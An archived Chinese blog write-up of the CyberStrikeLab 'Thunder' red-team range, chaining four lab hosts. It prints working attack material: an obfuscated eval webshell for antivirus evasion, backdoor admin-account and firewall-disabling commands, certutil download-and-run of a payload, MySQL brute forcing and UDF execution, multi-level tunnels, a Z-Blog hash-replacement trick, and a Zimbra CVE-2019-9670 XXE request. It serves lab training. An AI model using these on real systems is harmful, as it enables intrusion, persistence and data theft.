---
title: cyber-Thunder
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/cyber-thunder
published_at: '2026-01-23'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags:
- emo
summary: Thunder 思路，讲一下此靶场得拓扑图以及大概资产\n1 2 3 4 5 6 7 8 9 攻击机：172.16.233.2 靶机1：172.20.56.32/其内网：172.20.57.30（thinkphp拿shell+免杀上线cs）
  靶机2：172.20.57.98/其内网：10.0.0.65（爆破数据库MDU...
license: 版权归原作者所有
content_hash: sha256:5a4fb6430e48448fc37c964d65522057887b4fb9e88a5ea20f22c8d12ac8282a
---

> **原文标题**：cyber-Thunder
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/cyber-thunder>
> **发布日期**：2026-01-23 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# Thunder

思路，讲一下此靶场得拓扑图以及大概资产

```
攻击机：172.16.233.2

靶机1：172.20.56.32/其内网：172.20.57.30（thinkphp拿shell+免杀上线cs）

靶机2：172.20.57.98/其内网：10.0.0.65（爆破数据库MDUT登入，网络分离免杀+转发cs）

靶机3：10.0.0.34/其内网：10.1.1.78（zblog1.7.3漏洞）

靶机4：10.1.1.56（Zimbra 之xxe漏洞）
```

参考：[Cyberstrikelab-Thunder · HYH’s Blog](https://www.hyhforever.top/posts/2025/07/cyberstrikelab-thunder/#mysql)

[CyberStrikeLab-Thunder-WP - 破防剑客 - 博客园](https://www.cnblogs.com/sec-geek/articles/19029095)

[cyberstrikelab—Thunder-先知社区](https://xz.aliyun.com/news/16753)

## Thinkphp

访问发现是thinkphp

![image-20260123214411986](./images/01.webp)

直接一把梭

![image-20260123215854364](./images/02.webp)

拿flag

![image-20260123220122152](./images/03.webp)

本来想getshell，但是有杀软（`tasklist发现机器有360和defend`），得做一个免杀webshell

![image-20260123224057876](./images/04.webp)

```
<?php
function xorEncryptDecrypt($data, $key) {
    $keyLength = strlen($key);
    $result = '';

    for ($i = 0; $i < strlen($data); $i++) {
        $keyChar = $key[$i % $keyLength];
        $result .= chr(ord($data[$i]) ^ ord($keyChar));
    }

    return $result;
}

$originalData = $_REQUEST["a"];
$key =  $_REQUEST["b"];

$encryptedData = xorEncryptDecrypt($originalData, $key);
$decryptedData = xorEncryptDecrypt($encryptedData, $key);
echo @eval($decryptedData);
?>

//密码是a
```

我在虚拟机上线CS

```
sudo openvpn --config cyberstrikelab.com-Thunder.ovpn --keepalive 10 60 --route-nopull --route 172.20.56.32 255.255.255.255 &
```

```
./teamserver 172.16.233.2 111111
```

但是要上线免杀马，先下掩日

[GitHub - 1y0n/AV_Evasion_Tool: 掩日 - 免杀执行器生成工具](https://github.com/1y0n/AV_Evasion_Tool)

**注意，虽然可以用tcc，但是用tcc有点不好的是栅栏（随机）这个不能用！（生成exe显示生成但是不能生成，工具还是有点纰漏），最后还是有的gcc**

![image-20260130205145620](./images/05.webp)

sweetpotato提权到system

![image-20260130205434144](./images/06.webp)

添加用户

```
shell REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f
shell net user hack Admin@123 /add
shell net localgroup Administrators hack /add
shell netsh firewall set opmode disable
```

```
xfreerdp /u:hack /p:'Admin@123' /v:172.20.56.32 /cert:ignore /tls-seclevel:0 /drive:share,/mnt/xpw/kali_shard
```

然后关了360，上传fscan，stowaway,开扫

![image-20260130210607184](./images/07.png)

![image-20260130210814143](./images/08.png)

发现有个内网98机子，开了3306，题目提示提示说密码为`calab`,先搭建代理

```
./linux_x64_admin -l 172.16.233.2:8000 -s 123
win_agent.exe -c 172.16.233.2:8000 -s 123 --reconnect 8
```

## Mysq

### medusa 爆破数据库

然后爆破数据库用户

```
proxychains4 medusa -h 172.20.57.98 -U users.txt -p "cslab" -M mysql -n 3306
```

![image-20260130212943022](./images/09.webp)

### MDUT+本地上线cs

然后用MDUT连接，本来想在kali打，发现不行（kali的java环境不支持），那就本地打，记得本地搭代理后开全局代理，然后登入MDUT，然后UDF提权，然后就可以执行命令了

![image-20260130222333646](./images/10.webp)

接下来可以上马又要上线cs马，怎么搞？直接硬着头皮在win运行服务端，kali运行客户端，这样那就要端口转发了

```
./teamserver 172.16.233.2 111111
```

```
netsh interface portproxy reset
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=192.168.254.128 connectport=4444
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=50051 connectaddress=192.168.254.128 connectport=50051
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=50050 connectaddress=192.168.254.128 netsh interface portproxy show all
```

![5e74495cee939f81c2b2d43fcf306bf3](./images/11.webp)

记得要关防火墙，不然上线不了（powershell命令是`Set-NetFirewallProfile -All -Enabled False`）,这也是这个靶场的恶心的地方，搞个vpn麻烦的死。终于在本地上线了cs，然后虚拟机也可以这个vpn‘网络，若是要用proxychains4 。就改代理为vpn的ip

### 网络分离免杀+转发上线cs

然后想上马发现有杀软，所以要先免杀一下

![image-20260131002358311](./images/12.webp)

这个转发cs这样要生成c文件（注意这个host必须改成内网地址）

![image-20260131010011340](./images/13.webp)

然后网络分离免杀

![image-20260131010129910](./images/14.webp)

然后通过蚁剑上传，然后在MDUT打

```
certutil -urlcache -f -split http://172.20.57.30/orH.exe orH.exe
orH.exe http://172.20.57.30/orH.txt
```

上线成功，然后用坏土豆提权

![image-20260131012659157](./images/15.webp)

点击后会让你输入一个命令，输入（需要双引号包裹），然后就可以上线system的权限，然后就是拿flag

```
"\"orH.exe\" http://172.20.57.30/orH.txt"
```

![image-20260131012957739](./images/16.png)

依旧添加用户

```
shell REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f
shell net user hack Admin@123 /add
shell net localgroup Administrators hack /add
shell netsh firewall set opmode disable
```

```
proxychains4 xfreerdp /u:hack /p:'Admin@123' /v:172.20.57.98 /cert:ignore /tls-seclevel:0 /drive:share,/mnt/xpw/kali_shard
```

（当然本地可以远程连接更方便）然后杀软关了，上传fscan，stowaway,开扫

![image-20260201164723298](./images/17.webp)

### 二级代理

先搭建二级代理

```
admin端：
listen #监听
1
8889 #监听端口为8889

agent端：
shell C:\Users\hack\Desktop\win_agent.exe -c   172.20.57.98:8889 -s 123 --reconnect 8

admin端：
back
use 1
socks 6666
```

![image-20260201172128976](./images/18.webp)

也可以被动连接

```
shell C:\Users\hack\Desktop\win_agent.exe  -l  9006 -s 123

connect 172.20.57.98:9006
back
use 1
socks 6666
```

[frp多层内网隧道搭建 proxychains及proxyfier多层代理详细设置_frp代理-CSDN博客](https://blog.csdn.net/qingan6/article/details/130705151)

[Stowaway搭建多级网络代理 - 破防剑客 - 博客园](https://www.cnblogs.com/sec-geek/articles/19027695)

然后开扫，得到一个网址10.0.0.34

![image-20260201172643678](./images/19.webp)

搭建代理，但是死活访问不了10.0.0.34

![image-20260202220149070](./images/20.png)

![image-20260202220137136](./images/21.webp)

那就直接在node1端口转发

```
lcpport_listen 9080 10.0.0.34 80
```

![image-20260202220250420](./images/22.webp)

## zblog

### zblog1.7.3版本之修改密码+文件上传

![image-20260202220318936](./images/23.webp)

是一个zblog1.7.3版本的网站

![image-20260202220403539](./images/24.png)

giuhub上找源码来代码审计https://github.com/zblogcn/zblogphp/releases/tag/v1.7.3-3230

发现了密码的生成算法。

![image-20260202220640483](./images/25.webp)

直接那个数据库有

![image-20260202221559348](./images/26.webp)

```
mem_Guid:24d876c8772572cf839674c5a176e41c
mem_name:cslab
mem_Password:6e272dff11557a1e7ad35d0fdf1162c3
mem_email:null@null.com
```

所以有

```
import hashlib

ps = "123456"
guid = "24d876c8772572cf839674c5a176e41c"

first_hash = hashlib.md5(ps.encode('utf-8')).hexdigest()
result = hashlib.md5((first_hash + guid).encode('utf-8')).hexdigest()

print(result)

#30492f76a0fbcf3906cce8b4b566d6b6
```

然后数据库替换

![image-20260202222425890](./images/27.webp)

然后就登进，之后打一个nday,https://github.com/fengyijiu520/Z-Blog-

将github上这个shell.zba传上去即可，然后webshell连接木马,路径`/zb_users/theme/shell/template/shelll.php`密码:pass,由于我全局代理出了问题，只用了端口转发

![image-20260202222929002](./images/28.webp)

然后sudo提权看下有无高权限的文件

![image-20260202223036342](./images/29.png)

write.sh具有高权限，往该文件添加查看flag的命令

```
cat /root/*
```

然后执行

```
sudo /home/www/write.sh
```

![image-20260202223338272](./images/30.png)

## Zimbra

### 三级代理

发现还一层内网

![image-20260202223537938](./images/31.webp)

fscan扫10.1.1.78/24，得到一个10.1.1.56有东西

![image-20260202224817896](./images/32.webp)

扫全端口`fscan -h 10.1.1.56 -p 1-65535`，扫到一个cve-2019-9670-xxe

![image-20260202233617355](./images/33.webp)

搭代理吧

```
admin端：
listen #监听
1
9889 #监听端口为9889

agent端：
./linux_x64_agent -c 10.0.0.65:9889 -s 123

admin端：
back
use 2
socks 7777
```

继续端口转发

```
forward 7071 10.1.1.56:8443
```

然后访问`https://192.168.2.13:7071`

### cve-2019-9670-xxe

这里也可以进行检测漏洞，进一步确定了xxe

![image-20260202234840798](./images/34.webp)

```
POST /Autodiscover/Autodiscover.xml HTTP/1.1
Host: 192.168.2.13:7071
Cookie: ZM_TEST=true
Cache-Control: max-age=0
Sec-Ch-Ua: "Not?A_Brand";v="99", "Chromium";v="130"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Accept-Language: zh-CN,zh;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
Connection: keep-alive
Content-Length: 316
Content-Type: text/xml

<!DOCTYPE xxe [<!ELEMENT name ANY ><!ENTITY xxe SYSTEM "file:/root/flag.txt" >]><Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a"><Request><EMailAddress>test@test.com</EMailAddress><AcceptableResponseSchema>&xxe;</AcceptableResponseSchema></Request></Autodiscover>
```

![image-20260202232106088](./images/35.webp)

[zimbra攻防笔记-XXE+SSRF RCE – NooEmotionの摆烂屋](http://nooemotion.com/2023/02/16/zimbra%e6%94%bb%e9%98%b2%e7%ac%94%e8%ae%b0-xxessrf-rce/)

```
这套靶场免杀部分有的难搞，然后就是搭建代理，我只能做到这个转发端口访问web，目前还不会在proxifer做全局多级代理，不明白我为啥不行
```
